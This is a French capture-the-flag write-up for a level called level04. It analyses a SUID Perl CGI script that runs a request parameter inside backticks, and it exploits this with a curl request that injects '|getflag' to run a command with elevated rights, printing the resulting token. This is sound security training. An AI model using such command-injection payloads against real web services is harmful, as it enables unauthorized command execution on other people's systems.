# Fichiers et Permissions

```bash
$> pwd
/home/user/level04
$> ls -la
-rwsr-sr-x  1 flag04  level04  152 Mar  5  2016 level04.pl*
```

De nouveau level04.pl a le bit SUID active pour flag04.
L'extention .pl indique un fichier perl


# Analyse du fichier

```bash
$> cat level04
#!/usr/bin/perl
# localhost:4747
use CGI qw{param};
print "Content-type: text/html\n\n";
sub x {
  $y = $_[0];
  print `echo $y 2>&1`;
}
x(param("x"));
```

Le commentaire semble indiquer que le script tourne en local et est accessible via le port 4747.

Ce programme recupere le parametre nomme x dans une requete http, puis le print via echo.

## print `echo $y 2>&1`;

On note que cette ligne contient des backticks(``). Elle va donc executer la commande entre les backticks, puis print le resultat de cette commande.


# Reseau

```bash
$> ss -tunl
tcp    LISTEN     0      128                                                 :::4747                                               :::*     
$> curl http://localhost:4747/level04.pl?x=test
test
```

Il y a bien un server http au port 4747 et level04.pl affiche bien le parametre x envoye.


# Solution

```bash
$> curl "http://localhost:4747/level04.pl?x=|getflag"
Check flag.Here is your token : ne2searoevaevoem4ov4ar8ap
```

level04.pl va executer `echo | getflag 2>&1` avec les droits de flag04 puis afficher le resultat.


# Websites

https://fr.wikipedia.org/wiki/Perl_(langage)
https://fr.wikipedia.org/wiki/Common_Gateway_Interface
https://fr.wikipedia.org/wiki/Cross-site_scripting